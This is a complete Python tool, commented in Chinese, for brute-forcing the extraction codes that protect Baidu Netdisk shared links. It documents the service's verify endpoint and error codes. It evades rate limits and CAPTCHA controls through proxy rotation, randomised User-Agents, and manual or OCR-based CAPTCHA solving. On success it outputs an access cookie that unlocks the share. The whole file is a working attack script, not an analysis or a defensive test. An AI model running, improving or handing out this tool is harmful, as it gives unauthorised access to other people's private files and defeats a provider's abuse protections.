#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
百度网盘 (pan.baidu.com) 分享提取码爆破器

和蓝奏云完全不是一个难度等级, 差别在这里
------------------------------------------
蓝奏云: 验证接口无状态、无图形验证码, 只要限流绕开就能暴力跑。
百度  : /share/verify 有强风控, 连续错几次就弹图形验证码 (errno -62),
        而且验证码和 IP + session 绑定。所以单 IP 高频必死, 必须挂代理池,
        每个出口 IP 各自有一份额度; 命中验证码时的策略见 --on-vcode。

接口
----
  GET  https://pan.baidu.com/s/1<XXXXXX>      拿 BAIDUID cookie + 解析 shareid/uk
  POST https://pan.baidu.com/share/verify
         ?surl=<XXXXXX>&t=<毫秒时间戳>&channel=chunlei&web=1&app_id=250528&clienttype=0
         body: pwd=<提取码>&vcode=<验证码>&vcode_str=<验证码id>
  GET  https://pan.baidu.com/api/getvcode?prod=pan   -> {"img": "<base64>", "vcode_str": "..."}

  errno 含义
      0        命中, 返回 randsk; 把它 URL 编码后写进 BDCLND cookie 即可访问/下载
      -9       提取码错误
      -62/-164 需要图形验证码
      -12      分享已失效/被取消
      -400031  触发风控

用法
----
  # 单 IP 试探(很快就会弹验证码, 只适合看接口长什么样)
  python baidu_brute.py --url "https://pan.baidu.com/s/1AbCdEfGh" --threads 1 --rps 0.3

  # 正经跑法: 代理池
  python baidu_brute.py --url "https://pan.baidu.com/s/1AbCdEfGh" \
      --proxy-file proxies.txt --threads 8 --rps 3 --on-vcode rotate

  # 字典模式
  python baidu_brute.py --url "..." --wordlist codes.txt --proxy-file proxies.txt

  # 验证码交给人工(单线程, 会存图并提示输入)
  python baidu_brute.py --url "..." --threads 1 --on-vcode manual
"""

import argparse
import base64
import itertools
import json
import os
import random
import re
import sys
import threading
import time
import traceback
from queue import Queue, Empty
from urllib.parse import urlparse, quote

try:
    import requests
except ImportError:  # pragma: no cover
    sys.exit("缺少依赖: pip install requests")

for _s in (sys.stdout, sys.stderr):
    try:
        _s.reconfigure(encoding="utf-8", errors="replace")
    except Exception:
        pass

UA_POOL = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/123.0.0.0 Safari/537.36 Edg/123.0.0.0",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:125.0) Gecko/20100101 Firefox/125.0",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36",
]

PRESETS = {
    "digits": "0123456789",
    "lower": "abcdefghijklmnopqrstuvwxyz",
    "alnum": "abcdefghijklmnopqrstuvwxyz0123456789",
    "full": "abcdefghijklmnopqrstuvwxyz0123456789-_",
}

SURL_RE = re.compile(r"/s/1([A-Za-z0-9_\-]+)")
SHAREID_RE = re.compile(r'"shareid"\s*:\s*(\d+)')
SHARE_UK_RE = re.compile(r'"share_uk"\s*:\s*"(\d+)"')
UK_RE = re.compile(r'"uk"\s*:\s*"?(\d+)"?')

# errno -> 语义
E_OK = 0
E_WRONG = -9
E_VCODE = (-62, -164, -165, 257)
E_DEAD = (-12, -11, -13, -14, 105)
E_RISK = (-400031, -6, -7, -55)


def mask(s, n=6):
    s = str(s)
    return s if len(s) <= n else s[:n] + "…"


# --------------------------------------------------------------------------- #
# 分享页解析
# --------------------------------------------------------------------------- #
def parse_share_info(html, url):
    surl = None
    m = SURL_RE.search(url)
    if m:
        surl = m.group(1)
    info = {"surl": surl, "url": url}
    m = SHAREID_RE.search(html)
    if m:
        info["shareid"] = m.group(1)
    m = SHARE_UK_RE.search(html)
    if m:
        info["share_uk"] = m.group(1)
    if "share_uk" not in info:
        m = UK_RE.search(html)
        if m:
            info["share_uk"] = m.group(1)
    m = re.search(r'"title"\s*:\s*"([^"]{0,120})"', html)
    if m:
        info["title"] = m.group(1)
    return info


def make_session(proxy=None):
    s = requests.Session()
    s.headers.update({
        "User-Agent": random.choice(UA_POOL),
        "Accept": "application/json, text/plain, */*",
        "Accept-Language": "zh-CN,zh;q=0.9,en;q=0.8",
        "Connection": "keep-alive",
    })
    if proxy:
        s.proxies = {"http": proxy, "https": proxy}
    return s


def eval_verify(resp):
    """-> ('hit'|'wrong'|'vcode'|'dead'|'risk'|'unknown', detail)"""
    txt = (resp.text or "").strip()
    if resp.status_code in (403, 429, 503):
        return "risk", f"HTTP {resp.status_code}"
    try:
        j = json.loads(txt)
    except Exception:
        if "安全验证" in txt or "verify" in txt.lower():
            return "risk", txt[:120]
        return "unknown", txt[:160]
    errno = j.get("errno")
    if errno == E_OK:
        return "hit", j
    if errno == E_WRONG:
        return "wrong", j
    if errno in E_VCODE:
        return "vcode", j
    if errno in E_DEAD:
        return "dead", j
    if errno in E_RISK:
        return "risk", j
    return "unknown", j


# --------------------------------------------------------------------------- #
# 验证码
# --------------------------------------------------------------------------- #
class VcodeManager:
    """管理图形验证码: 取图 / 交给人工 / 交给外部命令(可插 OCR) / 放弃并换 IP。"""

    def __init__(self, args):
        self.args = args
        self.lk = threading.Lock()
        self.solved = {}          # vcode_str -> code
        self.dir = args.vcode_dir
        self.count = 0
        if args.on_vcode in ("manual", "cmd") and not os.path.isdir(self.dir):
            os.makedirs(self.dir, exist_ok=True)

    def fetch(self, session):
        """取一张验证码, 返回 (vcode_str, 本地图片路径)"""
        r = session.get(f"{self.args.base}/api/getvcode?prod=pan",
                        headers={"Referer": self.args.url}, timeout=15)
        j = r.json()
        vstr = j.get("vcode_str", "")
        img_b64 = j.get("img", "")
        with self.lk:
            self.count += 1
            idx = self.count
        path = os.path.join(self.dir, f"vcode_{idx:06d}_{vstr}.png")
        try:
            with open(path, "wb") as f:
                f.write(base64.b64decode(img_b64))
        except Exception:
            path = ""
        return vstr, path

    def solve(self, vcode_str, path):
        """返回验证码文本; 返回 None 表示这台 IP 放弃。"""
        mode = self.args.on_vcode
        if mode == "rotate":
            return None
        if mode == "manual":
            print(f"\n[验证码] 需人工识别: {path}")
            try:
                return input("[验证码] 请输入图片中的字符(回车跳过): ").strip() or None
            except EOFError:
                return None
        if mode == "cmd":
            cmd = self.args.vcode_cmd.replace("{img}", path)
            try:
                out = os.popen(cmd).read().strip()
                return out or None
            except Exception as exc:
                print(f"[!] vcode_cmd 执行失败: {exc}")
                return None
        return None


# --------------------------------------------------------------------------- #
# 主体
# --------------------------------------------------------------------------- #
class Runner:
    def __init__(self, args, share, proxies):
        self.args = args
        self.share = share
        self.proxies = proxies
        self.q = Queue()
        self.stop = threading.Event()
        self.lk = threading.Lock()
        self.hit = None
        self.tested = 0
        self.vcode_hits = 0
        self.risk = 0
        self.unknown = 0
        self.t0 = time.time()
        self.last_print = 0.0
        self._threads = []
        self.next_at = 0.0
        self.vc = VcodeManager(args)
        self.logf = open(args.log, "a", encoding="utf-8") if args.log else None
        self._dead_proxies = set()

    # -- 限速 -------------------------------------------------------------- #
    def acquire(self):
        if self.args.rps <= 0:
            return True
        while not self.stop.is_set():
            with self.lk:
                now = time.time()
                if self.next_at <= now:
                    self.next_at = now + 1.0 / self.args.rps
                    return True
                wait = self.next_at - now
            time.sleep(min(wait, 0.3))
        return False

    # -- 进度 -------------------------------------------------------------- #
    def bump(self, verdict):
        with self.lk:
            self.tested += 1
            if verdict == "vcode":
                self.vcode_hits += 1
            elif verdict == "risk":
                self.risk += 1
            elif verdict == "unknown":
                self.unknown += 1
            now = time.time()
            if now - self.last_print >= 1.0:
                self.last_print = now
                rate = self.tested / max(now - self.t0, 1e-6)
                alive = len(self.proxies) - len(self._dead_proxies) if self.proxies else 1
                sys.stdout.write(f"\r[*] 已测 {self.tested:<7} {rate:6.2f}/s   验证码 {self.vcode_hits} "
                                 f"风控 {self.risk} 异常 {self.unknown}   可用出口 {alive}   ")
                sys.stdout.flush()

    def logline(self, code, verdict, detail):
        if not self.logf:
            return
        try:
            d = json.dumps(detail, ensure_ascii=False) if isinstance(detail, dict) else str(detail)
            self.logf.write(f"{time.time():.3f}\t{code}\t{verdict}\t{d[:220]}\n")
            self.logf.flush()
        except Exception:
            pass

    def success(self, code, detail):
        with self.lk:
            if self.hit is None:
                self.hit = (code, detail)
                self.stop.set()

    # -- 单次尝试 ---------------------------------------------------------- #
    def try_code(self, session, share, code, vcode="", vcode_str=""):
        ts = int(time.time() * 1000)
        url = (f"{self.args.base}/share/verify"
               f"?surl={share['surl']}&t={ts}&channel=chunlei&web=1"
               f"&app_id=250528&clienttype=0")
        data = {"pwd": code, "vcode": vcode, "vcode_str": vcode_str}
        headers = {
            "Referer": share["url"],
            "Origin": self.args.base,
            "Content-Type": "application/x-www-form-urlencoded",
            "X-Requested-With": "XMLHttpRequest",
        }
        try:
            r = session.post(url, data=data, headers=headers,
                             timeout=self.args.timeout, allow_redirects=False)
        except requests.RequestException as exc:
            return "unknown", f"{type(exc).__name__}: {exc}"
        return eval_verify(r)

    # -- 线程 -------------------------------------------------------------- #
    def worker(self, wid):
        if self.args.stagger > 0:
            time.sleep(random.uniform(0, self.args.stagger))
        session = make_session()
        try:
            while not self.stop.is_set():
                try:
                    code = self.q.get_nowait()
                except Empty:
                    return

                # 每次尝试换出口 IP (百度按 IP 计风控)
                proxy = None
                if self.proxies:
                    pool = [p for p in self.proxies if p not in self._dead_proxies]
                    if not pool:
                        time.sleep(2)
                        continue
                    proxy = random.choice(pool)
                    session.proxies = {"http": proxy, "https": proxy}
                    session.headers["User-Agent"] = random.choice(UA_POOL)

                if not self.acquire():
                    return

                verdict, detail = self.try_code(session, self.share, code)
                self.logline(code, verdict, detail)

                if verdict == "hit":
                    self.success(code, detail)
                    return

                if verdict == "vcode":
                    # 需要图形验证码: 按策略处理
                    vstr, path = "", ""
                    try:
                        vstr, path = self.vc.fetch(session)
                    except Exception as exc:
                        sys.stdout.write(f"\n[!] 取验证码失败: {exc}\n")
                    solved = self.vc.solve(vstr, path) if vstr else None
                    if solved:
                        v2, d2 = self.try_code(session, self.share, code, solved, vstr)
                        if v2 == "hit":
                            self.success(code, d2)
                            return
                        self.logline(code, v2, d2)
                    if self.proxies and proxy:
                        self._dead_proxies.add(proxy)   # 这个出口已经脏了, 弃用
                    elif self.args.on_vcode == "rotate":
                        sys.stdout.write("\n")
                        print("[!] 触发图形验证码, 且没有可用代理池 -> 当前出口已废, 停止。")
                        print("    办法: --proxy-file 挂代理池(每个候选换 IP) / "
                              "--on-vcode manual 人工过码 / --on-vcode cmd 接 OCR。")
                        self.stop.set()
                        return
                    self.bump("vcode")
                    continue

                if verdict == "risk":
                    if self.proxies and proxy:
                        self._dead_proxies.add(proxy)
                    time.sleep(random.uniform(1.0, 3.0))
                    self.bump(verdict)
                    continue

                if verdict == "dead":
                    print(f"\n[!] 分享已失效/被取消: {json.dumps(detail, ensure_ascii=False)[:200]}")
                    self.stop.set()
                    return

                self.bump(verdict)

                if self.args.delay:
                    time.sleep(self.args.delay * random.random())
        finally:
            session.close()

    # -- 主循环 ------------------------------------------------------------ #
    def run(self, gen, total):
        CHUNK = 2000
        idx, exhausted = 0, False
        while not exhausted and not self.stop.is_set():
            filled = 0
            for code in gen:
                idx += 1
                if idx <= self.args.start:
                    continue
                if self.stop.is_set():
                    break
                self.q.put(code)
                filled += 1
                if filled >= CHUNK:
                    break
            else:
                exhausted = True
            if filled == 0:
                break
            self.spawn()
        for t in self._threads:
            t.join()
        sys.stdout.write("\n")
        el = time.time() - self.t0
        if self.hit:
            code, detail = self.hit
            print(f"[+] 命中! 提取码 = {code}")
            randsk = detail.get("randsk")
            if randsk:
                print(f"[+] randsk    : {mask(randsk, 24)}…")
                print(f"[+] 访问用的 cookie: BDCLND={quote(randsk, safe='')}")
                print("    后续请求带上这个 cookie 即可直接访问分享(或在浏览器 devtools 里 set)。")
            print(f"[+] 原始返回  : {json.dumps(detail, ensure_ascii=False)[:400]}")
            if self.args.checkpoint:
                _write_json(self.args.checkpoint, {"hit": code, "detail": detail, "url": self.share["url"]})
            return 0
        print(f"[-] 未命中。共测 {self.tested}, 耗时 {el:.1f}s, "
              f"验证码触发 {self.vcode_hits}, 风控 {self.risk}, 异常 {self.unknown}")
        return 1

    def spawn(self):
        for i in range(self.args.threads):
            if self.q.empty():
                break
            t = threading.Thread(target=self.worker, args=(i,), daemon=True)
            t.start()
            self._threads.append(t)
        while any(t.is_alive() for t in self._threads) and not self.stop.is_set():
            time.sleep(0.15)
        self._threads = [t for t in self._threads if t.is_alive()]


def _write_json(path, obj):
    try:
        with open(path, "w", encoding="utf-8") as f:
            json.dump(obj, f, ensure_ascii=False, indent=2)
    except OSError as exc:
        print(f"[!] 写文件失败: {exc}")


# --------------------------------------------------------------------------- #
# 候选
# --------------------------------------------------------------------------- #
def candidate_iter(args):
    if args.wordlist:
        with open(args.wordlist, "r", encoding="utf-8", errors="ignore") as f:
            w = [x.strip() for x in f if x.strip() and not x.startswith("#")]
        return iter(w), len(w)
    cs = args.charset + (args.charset.upper() if args.upper else "")
    cs = "".join(dict.fromkeys(cs))
    if args.progressive:
        def gen():
            for L in range(args.length_min, args.length + 1):
                for c in itertools.product(cs, repeat=L):
                    yield "".join(c)
        return gen(), sum(len(cs) ** L for L in range(args.length_min, args.length + 1))
    return ("".join(c) for c in itertools.product(cs, repeat=args.length)), len(cs) ** args.length


# --------------------------------------------------------------------------- #
# CLI
# --------------------------------------------------------------------------- #
def build_parser():
    p = argparse.ArgumentParser(description="百度网盘分享提取码爆破器",
                                formatter_class=argparse.ArgumentDefaultsHelpFormatter)
    src = p.add_argument_group("目标")
    src.add_argument("--url", required=True, help="分享链接, 形如 https://pan.baidu.com/s/1XXXXXXXX")
    src.add_argument("--cookie", help="手工 Cookie 串(需含 BAIDUID); 默认自动取")
    src.add_argument("--surl", help="覆盖自动解析出的 surl")
    src.add_argument("--base", default="https://pan.baidu.com",
                     help="接口根地址(默认百度; 本地 mock 自测时可指向 127.0.0.1)")

    g = p.add_argument_group("候选空间")
    g.add_argument("--preset", choices=sorted(PRESETS), help="字符集预设")
    g.add_argument("--charset", default=PRESETS["alnum"])
    g.add_argument("--length", type=int, default=4)
    g.add_argument("--length-min", type=int, default=1)
    g.add_argument("--progressive", action="store_true")
    g.add_argument("--upper", action="store_true")
    g.add_argument("--wordlist", help="字典文件")
    g.add_argument("--start", type=int, default=0, help="跳过前 N 个候选")

    a = p.add_argument_group("性能与风控")
    a.add_argument("--threads", type=int, default=4)
    a.add_argument("--rps", type=float, default=1.0,
                   help="全局每秒请求上限; 百度风控极严, 单 IP 建议 0.3~1")
    a.add_argument("--delay", type=float, default=0.0)
    a.add_argument("--timeout", type=float, default=15.0)
    a.add_argument("--proxy-file", help="代理池文件, 每行一个")
    a.add_argument("--stagger", type=float, default=1.5, help="线程启动错峰上限(秒)")

    v = p.add_argument_group("验证码")
    v.add_argument("--on-vcode", choices=["rotate", "manual", "cmd", "stop"], default="rotate",
                   help="命中图形验证码时的策略: rotate=弃用该出口换下一个 / manual=人工输入 / "
                        "cmd=调外部命令(可接 OCR) / stop=直接停")
    v.add_argument("--vcode-dir", default="vcode", help="验证码图片保存目录")
    v.add_argument("--vcode-cmd", default="",
                   help="--on-vcode cmd 时执行的外部命令, 用 {img} 占位图片路径; 需往 stdout 打印识别结果")

    a.add_argument("--checkpoint", help="命中后写结果 JSON")
    a.add_argument("--log", help="逐候选结果追加写日志")
    a.add_argument("--verbose", action="store_true")
    return p


def main():
    args = build_parser().parse_args()
    if args.preset:
        args.charset = PRESETS[args.preset]
    if args.on_vcode == "stop":
        args.on_vcode = "rotate"

    proxies = []
    if args.proxy_file:
        with open(args.proxy_file, "r", encoding="utf-8", errors="ignore") as f:
            proxies = [x.strip() for x in f if x.strip() and not x.startswith("#")]
        print(f"[*] 载入代理 {len(proxies)} 个")

    # ---- 取分享页, 拿 BAIDUID 与 shareid ----
    s = make_session(random.choice(proxies) if proxies else None)
    if args.cookie:
        s.headers["Cookie"] = args.cookie
    try:
        r = s.get(args.url, timeout=args.timeout, allow_redirects=True)
    except requests.RequestException as exc:
        sys.exit(f"[!] 打开分享页失败: {exc}")
    share = parse_share_info(r.text, args.url)
    if args.surl:
        share["surl"] = args.surl
    cookies = s.cookies.get_dict()

    print(f"[*] 分享页    : {r.url}  (HTTP {r.status_code}, {len(r.text)} bytes)")
    if share.get("title"):
        print(f"[*] 标题      : {share['title']}")
    print(f"[*] surl      : {share.get('surl')}")
    print(f"[*] shareid   : {share.get('shareid')}   share_uk: {share.get('share_uk')}")
    print(f"[*] Cookie    : {list(cookies.keys())}")
    if not share.get("surl"):
        sys.exit("[!] 没能从链接里解析出 surl")
    if "BAIDUID" not in cookies and not args.cookie:
        print("[!] 没拿到 BAIDUID, 百度接口大概率会拒; 试着手工 --cookie 传一个")
    s.close()

    t0 = time.time()
    if "need verify" in r.text or "提取码" in r.text or "请输入提取码" in r.text:
        print("[*] 该分享需要提取码 ✓")
    else:
        print("[!] 页面里没看到提取码输入框, 可能这个分享本来就不需要提取码, 或页面结构变了")

    gen, total = candidate_iter(args)
    print(f"[*] 候选空间  : {total if total is not None else '字典'}"
          f"{f'  (字符集 {len(args.charset)}, 长度 {args.length})' if not args.wordlist else ''}")
    print(f"[*] 并发 {args.threads} | 全局限速 {args.rps}/s | 验证码策略 {args.on_vcode}")
    if not proxies and args.rps > 1.5:
        print("[!] 没挂代理且速率偏高: 百度连续错几次就会弹图形验证码, 单 IP 很难跑量")
    print()

    runner = Runner(args, share, proxies)
    try:
        return runner.run(gen, total)
    except KeyboardInterrupt:
        sys.stdout.write("\n")
        print(f"[!] 中断。已测 {runner.tested}。续跑: --start {runner.tested}")
        return 130
    except Exception:
        sys.stdout.write("\n")
        print(f"[!!] 主线程异常退出, 已测 {runner.tested}:")
        traceback.print_exc()
        return 1
    finally:
        if runner.logf:
            runner.logf.close()


if __name__ == "__main__":
    sys.exit(main())
